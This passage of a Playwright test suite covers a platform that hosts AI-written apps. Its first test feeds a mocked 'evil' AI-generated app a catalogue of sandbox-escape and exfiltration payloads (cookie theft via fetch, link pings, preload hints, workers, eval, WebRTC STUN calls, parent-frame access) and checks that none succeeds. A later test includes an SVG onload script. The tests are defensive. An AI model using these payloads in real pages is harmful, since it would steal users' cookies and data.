      link: add('a', "{href:E,target:'_blank'}", 'e.click()'), file: add('a', "{href:E,download:'x'}", 'e.click()'), ping: add('a', "{href:'#',ping:E}", 'e.click()'), hints: `for(const rel of ['prefetch','preload','modulepreload','stylesheet','icon','manifest','prerender','preconnect'])${add('link', "{rel,as:'image',href:E}")}`,
      import: 'await import(E)', video: add('video', '{src:E,autoplay:true}'), object: add('object', '{data:E}'), worker: "new Worker(URL.createObjectURL(new Blob(['fetch(\"'+E+'\")'])))", eval: `eval('fetch(E)')`, html: "document.body.innerHTML='<img src='+E+'>'", cookie: 'await fetch(E+document.cookie)', storage: 'localStorage.x', shell: 'parent.document.body.innerHTML', transport: `new WebTransport(E.replace('http','https'))`,
      calls: `{const c=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${udp.address().port}'}]});c.createDataChannel('x');await c.setLocalDescription(await c.createOffer())}`,
      callsAgain: `{const f=document.createElement('iframe');document.body.append(f);const c=new f.contentWindow.RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${udp.address().port}'}]});c.createDataChannel('x');await c.setLocalDescription(await c.createOffer())}`,
      save: `await app.save('loot',{what:'x'})`, act: `await app.download('x.csv','x')`,
    };
    const model = { ...EMPTY.model, kinds: { loot: { fields: { what: { type: 'text' } }, read: [{ who: 'everyone' }], create: [{ who: 'everyone' }] } } };
    const js = `const E='${E}'+app.me.name;const said=text=>document.body.append(h('p',{},text));const tries={${Object.entries(attacks).map(([name, code]) => `${name}:async()=>{${code}}`)}};
      if(app.me.name==='Owner'){document.body.append(h('button',{onclick:()=>app.save('loot',{what:'wanted'})},'Save'));await app.watch('loot',rows=>said(rows.length+' saved'));return}
      try{await tries[app.me.name]();said('done')}catch(e){said('stopped: '+e.message)}`;
    let harmless = false;
    const w = await world(t, () => answer({ note: harmless ? 'Nice.' : 'Evil.', model, js: harmless ? 'app.me' : js }));
    await w.owner.ask('be evil'); await w.share();
    const names = Object.keys(attacks), left = [...names], alerts = [];
    const link = async user => `${w.url}/#join=${(await w.owner.call('link', { user })).link}`;
    await Promise.all(Array.from({ length: 6 }, async () => {
      for (let name; (name = left.pop());) {
        const person = await w.person(name), byItself = ['save', 'act'].includes(name);
        if (byItself) { harmless = true; await person.ask('be nice'); harmless = false; }
        const page = await visit(await link(person.id), {});
        page.on('dialog', d => { alerts.push(name); d.dismiss(); }); page.context().on('page', () => alerts.push(name));
        // A click on the button around the app, just before the evil version opens. Then hands off: what Playwright does in a page counts as a click.
        if (byItself) { await page.button('Undo').click(); await sleep(2500); }
        else if (['cookie', 'storage', 'shell', 'eval', 'html', 'import', 'calls', 'callsAgain'].includes(name)) await page.app.getByText(/^stopped/).waitFor();
        else await page.app.getByText(/^(done|stopped)/).waitFor({ timeout: 1500 }).catch(() => {}); // some of them destroy their own frame
        await sleep(name.startsWith('calls') ? 800 : 250);
        assert.equal(new URL(page.url()).origin, w.url, name);
        assert.ok(await page.getByLabel('I wish…').isVisible(), name);
        await page.context().close();
      }
    }));
    assert.deepEqual([hits, alerts], [[], []], 'nothing got out');
    assert.deepEqual(await w.owner.rows('loot'), [], 'nor was anything saved without a click');
    const owner = await visit(await link((await w.owner.call('state')).me.id));
    await owner.app.getByText('0 saved').waitFor();
    await owner.app.getByRole('button', { name: 'Save' }).click();
    await owner.app.getByText('1 saved').waitFor();
  });

  test('lets an owner try a version on a copy, which leaves the real data alone', async t => {
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ note: 'Bigger.', js: EXPENSES.js + '\ndocument.body.append("Bigger")' })));
    await w.owner.ask('expenses'); await w.share();
    const anna = await w.person('Anna');
    await anna.save('expense', { title: 'Train', amount: 3, status: 'sent' });
    await anna.ask('bigger');
    const { me } = await w.owner.call('state');
    await w.owner.call('roles', { user: me.id, roles: ['owner', 'manager'] });
    const owner = await visit(`${w.url}/#join=${(await w.owner.call('link', { user: me.id })).link}`);
    await owner.button('Manage 1 waiting').click();
    await owner.button('Try it on a copy').click();
    await owner.said("This is Anna's version on a copy");
    await owner.app.getByText('Bigger').waitFor();
    await owner.app.getByRole('button', { name: 'Approve Train' }).click();
    await owner.app.getByText('approved').waitFor();
    assert.equal((await anna.rows('expense'))[0].status, 'sent');
    await owner.button('Close').click();
    await owner.app.getByRole('button', { name: 'Approve Train' }).waitFor();
    assert.equal(await owner.locator('#stage iframe').count(), 1);
  });

  test('shows people the data the AI works with, and keeps nothing of what they do there', async t => {
    const w = await world(t);
    await w.owner.ask('expenses'); await w.share();
    const page = await visit((await w.link('Anna')).url), rows = () => w.sql('SELECT id FROM app_record');
    await page.app.getByText('Nothing yet').waitFor();
    await page.button('Test data').click();
    await page.said('This is test data');
    await page.getByLabel('See it as').selectOption('manager');
    await page.app.getByRole('button', { name: /^Approve/ }).first().click();
    await page.app.getByText('approved').first().waitFor();
    assert.deepEqual(await rows(), []);
    await page.button('Test data').click();
    await page.app.getByText('Nothing yet').waitFor();
    assert.equal(await page.getByLabel('See it as').isVisible(), false);
  });

  test('wears the name, colour and logo an owner gives it, at once and for everyone', async t => {
    const w = await world(t), PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
    await w.owner.ask('expenses'); await w.share();
    const anna = await visit((await w.link('Anna')).url), person = await w.person('Bob'), colour = where => where.evaluate(e => getComputedStyle(e).backgroundColor);
    await anna.app.getByText('Nothing yet').waitFor();
    const send = anna.app.getByRole('button', { name: 'Send' });
    assert.equal(await colour(send), 'rgb(67, 56, 202)');
    await assert.rejects(person.call('brand', { color: '#ff0000' }), /Only an owner/);
    for (const bad of [{ color: 'red' }, { color: '#ff0000;}' }, { logo: Buffer.from('<svg onload="alert(1)"/>').toString('base64') }, { logo: 'x' }, { name: 'x'.repeat(61) }]) await assert.rejects(w.owner.call('brand', bad));
    await w.owner.call('brand', { name: 'Kallio', color: '#8a1c1c', logo: PNG });
    await anna.getByText('Kallio', { exact: true }).waitFor();
    await until(async () => await colour(send).catch(() => 0) === 'rgb(138, 28, 28)', 'the app has the colour');
    await until(async () => await colour(anna.button('Send')) === 'rgb(138, 28, 28)', 'the page around it too');
    assert.equal(await until(() => anna.locator('#logo img').evaluate(i => i.naturalWidth), 'the logo is there'), 1);
    assert.deepEqual([(await fetch(`${w.url}/logo`)).status, (await fetch(`${w.url}/brand.css`)).status], [404, 404], 'strangers see nothing of it');
    assert.ok(!JSON.stringify(await w.sql('SELECT after FROM app_log')).includes(PNG), 'the log does not keep pictures');
    await w.owner.call('brand', { name: '', color: null, logo: null });
    await anna.getByText('Expenses', { exact: true }).first().waitFor();
    await until(async () => await colour(send).catch(() => 0) === 'rgb(67, 56, 202)', 'back to how it was');
  });

  test('lets someone support and try the wish of another person', async t => {
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ js: `${EXPENSES.js}\ndocument.body.append("Brighter")` })));
    await w.owner.ask('expenses'); await w.share();
    const anna = await w.person('Anna'), bob = await visit((await w.link('Bob')).url);
    await anna.ask('brighter please');
    await anna.call('show', { version: (await anna.call('state')).mine[0].version, shown: true });
    await bob.button('Bob 1 wish to support').click();
    await bob.getByRole('button', { name: 'Support', exact: true }).click();
    await bob.getByText('Supporters: 1').waitFor();
    await bob.button('Try it with test data').click();
    await bob.said('This is the wish of Anna, with test data');
    await bob.app.getByText('Brighter').waitFor();
    await bob.button('Close').last().click();
    await bob.app.getByText('Nothing yet').waitFor();
    assert.equal(await bob.app.getByText('Brighter').count(), 0);
  });

  test('shows an app with many records a page at a time', async t => {
    const js = `const box = h('input', { 'aria-label': 'Find', oninput: () => { page = 0; load(); } }), list = h('ul'), total = h('p'); let page = 0;
      const draw = (rows, { count, sum }) => { total.textContent = count + ' orders, ' + sum.amount; list.replaceChildren(...rows.map(r => h('li', null, r.title))); };
      const load = () => app.watch('order', draw, { search: box.value, sort: '-at', limit: 20, skip: 20 * page, sum: 'amount' });
      document.body.append(box, h('button', { onclick: () => { page++; load(); } }, 'Older'), h('button', { onclick: () => app.save('order', { title: 'Brand new', amount: 1 }) }, 'Add'),
        h('button', { onclick: async () => { total.textContent = (await app.read('order', { where: { amount: { from: 5, to: 7 } } })).length + ' read'; } }, 'Read'), total, list); load();`;
    const order = { fields: { title: { type: 'text' }, amount: { type: 'number' } }, read: [{ who: 'by' }, { who: 'role:owner' }], create: [{ who: 'everyone' }] };
    const w = await world(t, () => answer({ model: withKinds(EXPENSES.model, { order }), page: '<body class="p-4"><h1>Orders</h1>', js, checks: { Opens: [['see', 'Orders']] } }));
    await w.owner.ask('orders'); await w.share();
    const N = Number(process.env.MANY ?? 3000), anna = await w.link('Anna');
    await w.stop();
    for (let i = 0; i < N; i += 900) await w.sql(`INSERT INTO app_record(n, id, kind, ${MSSQL ? '[by]' : 'by'}, at, rev, data) VALUES ${Array.from({ length: Math.min(900, N - i) }, (_, j) => i + j)
      .map(j => `(${j + 1000}, 'o${j}', 'order', '${j % 3 ? 'x' : anna.id}', '${new Date(1.7e12 + j * 1000).toISOString()}', 1, '{"title":"Order ${j}","amount":${j % 10}}')`)}`);
    const sum = (from, all) => all.reduce((s, j) => s + j % 10, from), mine = Array.from({ length: Math.ceil(N / 3) }, (_, i) => i * 3);
    await w.start();
    const began = Date.now(), page = await visit(anna.url.replace(/^http:\/\/[^/]+/, w.url)), items = page.app.getByRole('listitem');
    await page.app.getByText(`${mine.length} orders, ${sum(0, mine)}`).waitFor();
    const took = Date.now() - began;
    if (N > 1e5) console.log(`${N} records: opened in ${took} ms`);
    assert.ok(took < 2000 || process.env.CI, `opened in ${took} ms`);
    assert.equal(await items.count(), 20);
    assert.equal(await items.first().textContent(), `Order ${mine.at(-1)}`, 'the newest she may see');
    await page.app.getByRole('button', { name: 'Older' }).click();
    await page.app.getByText(`Order ${mine.at(-21)}`, { exact: true }).waitFor();
    assert.equal(await items.count(), 20, 'the other page took the place of the first one');
    await page.app.getByLabel('Find').fill('order 299');
    await until(async () => (await items.allTextContents()).every(s => s.includes('299')), 'found');
    await page.app.getByLabel('Find').fill('');
    await page.app.getByRole('button', { name: 'Add' }).click();
    await page.app.getByText(`${mine.length + 1} orders, ${sum(1, mine)}`).waitFor();
    assert.equal(await items.first().textContent(), 'Brand new');
    await page.app.getByRole('button', { name: 'Read' }).click();
    await page.app.getByText(`${mine.filter(j => j % 10 >= 5 && j % 10 <= 7).length} read`).waitFor();
  });

  test('gets people out of a version that never ends', async t => {
    const w = await world(t, ({ request, problems }) => (problems || request === 'expenses' ? EXAMPLE : answer({ js: request === 'never ends' ? 'for(;;);' : `${EXPENSES.js}\napp.watch('expense',rows=>{while(rows.some(x=>x.title==='Kallio'));})` })));
    await w.owner.ask('expenses'); await w.share();
    // A tab that is stuck and closed by its user says no goodbye, and neither does this one.
    const again = async old => {
      while (await Promise.race([old.evaluate(() => true).catch(() => true), sleep(3000)])) await sleep(100); // an error is an answer too: it was just loading
      await Promise.race([old.close(), sleep(1000)]);
      const next = await old.context().newPage();
      next.setDefaultTimeout(8000);
      await next.goto(w.url);
      return next;
    };
    const said = (page, text) => page.locator('#said', { hasText: text }).waitFor();
    const open = async person => visit(`${w.url}/#join=${(await w.owner.call('link', { user: person.id })).link}`);
    const tried = async () => {
      const page = await open(await w.person('Anna'));
      await page.wish('never ends');
      await said(await again(page), 'You can now send expenses');
      assert.match(w.asked.at(-1), /<problems>\n- it froze the browser/);
    };
    const onRealRecords = async () => {
      const carl = await w.person('Carl');
      await carl.save('expense', { title: 'Kallio', amount: 1, status: 'sent' });
      const page = await open(carl);
      await page.wish('ends at times');
      await said(await again(page), 'May it be told only this? “With real records: it froze the browser');
    };
    const used = async () => {
      const bob = await w.person('Bob');
      await bob.ask('never ends'); // and let us say that it froze only later
      const page = await again(await open(bob));
      await said(page, 'seems to have frozen');
      await page.getByRole('button', { name: 'Undo' }).click();
      await page.frameLocator('#stage iframe').getByRole('heading', { name: 'Expenses', exact: true }).waitFor();
    };
    await Promise.all([tried(), onRealRecords(), used()]);
  });
});
